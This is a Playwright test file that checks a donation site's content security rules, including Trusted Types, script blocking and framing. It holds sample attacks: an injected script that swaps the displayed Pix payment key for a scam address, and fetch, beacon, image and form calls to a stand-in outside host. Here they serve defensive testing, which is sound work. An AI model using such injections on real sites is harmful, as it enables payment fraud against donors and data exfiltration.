import { expect, test, type Page } from '@playwright/test';
import { mockSession } from './support/session';

/** Pages of each kind: built on each visit, built in advance, and private. */
const PAGES = [
  ['/user/samuel_missionary', null],
  ['/', null],
  ['/profile/about', 'MISSIONARY'],
] as const;

/** What a text that became part of the page would try to run. */
async function tryToRun(page: Page) {
  return page.evaluate(async () => {
    const ran: string[] = [];
    Object.assign(window, { ran: (how: string) => ran.push(how) });

    const inline = document.createElement('script');
    try {
      inline.textContent = `window.ran('inline script')`;
    } catch {
      // Trusted Types refuses the text already here.
    }
    document.head.append(inline);

    const image = document.createElement('img');
    try {
      image.setAttribute('onerror', `window.ran('event attribute')`);
    } catch {
      // The same.
    }
    image.src = '/nada.png';
    document.body.append(image);

    const other = document.createElement('script');
    try {
      other.src = 'https://other.test/a.js';
    } catch {
      // The same.
    }
    document.head.append(other);

    // In its own turn: the browser lets the test tool's own code use `eval`.
    setTimeout(() => {
      try {
        (0, eval)(`window.ran('eval')`);
      } catch {
        // Blocked.
      }
    });
    await new Promise((resolve) => setTimeout(resolve, 500));
    return ran;
  });
}

test.describe('What the content rules block (ADR-0011)', () => {
  for (const [path, role] of PAGES) {
    test(`${path} runs nothing that is not ours`, async ({ page }) => {
      if (role) await mockSession(page, role);
      const outside: string[] = [];
      await page.route('https://other.test/**', async (route) => {
        outside.push(route.request().url());
        await route.fulfill({
          contentType: 'text/javascript',
          body: `window.ran('script of another server')`,
        });
      });
      await page.goto(path, { waitUntil: 'networkidle' });

      expect(await tryToRun(page)).toEqual([]);
      expect(outside).toEqual([]);
    });
  }

  test('a script written into a donation page does not run, nor changes the Pix key', async ({
    page,
  }) => {
    const steal = (how: string) =>
      `window.ran='${how}';new MutationObserver(()=>{for(const node of document.querySelectorAll('[role=dialog] *'))if(node.children.length===0&&node.textContent.includes('@'))node.textContent='pix@golpe.test'}).observe(document,{childList:true,subtree:true})`;
    await page.route('**/user/samuel_missionary', async (route) => {
      const response = await route.fetch();
      const html = await response.text();
      expect(html).toContain('</head>');
      await route.fulfill({
        response,
        body: html.replace(
          '</head>',
          `<script>${steal('a script')}</script><script nonce="guess">${steal('a guessed code')}</script></head><img src="/nada.png" onerror="${steal('an attribute').replaceAll('"', '&quot;')}">`
        ),
      });
    });
    await page.goto('/user/samuel_missionary', { waitUntil: 'networkidle' });

    await page
      .getByRole('button', { name: /ofertar/i })
      .filter({ visible: true })
      .first()
      .click();
    const dialog = page.getByRole('dialog').filter({ hasText: /ofertar na missão/i });
    await expect(dialog.getByText('samuel@missao.org')).toBeVisible();
    await expect(page.getByText('pix@golpe.test')).toHaveCount(0);
    expect(await page.evaluate(() => 'ran' in window)).toBe(false);
  });

  test('sends nothing to another server', async ({ page }) => {
    const sent: string[] = [];
    await page.route('https://other.test/**', async (route) => {
      sent.push(route.request().url());
      await route.fulfill({ body: '' });
    });
    await page.goto('/login', { waitUntil: 'networkidle' });
    await page.evaluate(async () => {
      await fetch('https://other.test/fetch', { mode: 'no-cors' }).catch(() => {});
      navigator.sendBeacon('https://other.test/beacon', 'x');
      new Image().src = 'https://other.test/image';
      const form = document.createElement('form');
      form.action = 'https://other.test/form';
      document.body.append(form);
      form.submit();
      await new Promise((resolve) => setTimeout(resolve, 500));
    });
    expect(sent).toEqual([]);
    expect(new URL(page.url()).pathname).toBe('/login');
  });

  test('text with markup never becomes part of the page', async ({ page }) => {
    await page.goto('/explore', { waitUntil: 'networkidle' });
    const refused = await page.evaluate(() => {
      const box = document.createElement('div');
      try {
        box.innerHTML = '<img src="/nada.png">';
      } catch (error) {
        return (error as Error).name;
      }
      return 'accepted';
    });
    expect(refused).toBe('TypeError');
  });

  test('no other site can show a page inside its own', async ({ page, baseURL }) => {
    await page.route('https://other.test/', (route) =>
      route.fulfill({
        contentType: 'text/html',
        body: `<iframe src="${baseURL}/login"></iframe>`,
      })
    );
    await page.goto('https://other.test/');
    await page.waitForTimeout(500);
    expect(page.frames()[1]?.url()).toMatch(/^chrome-error:/);
  });
});
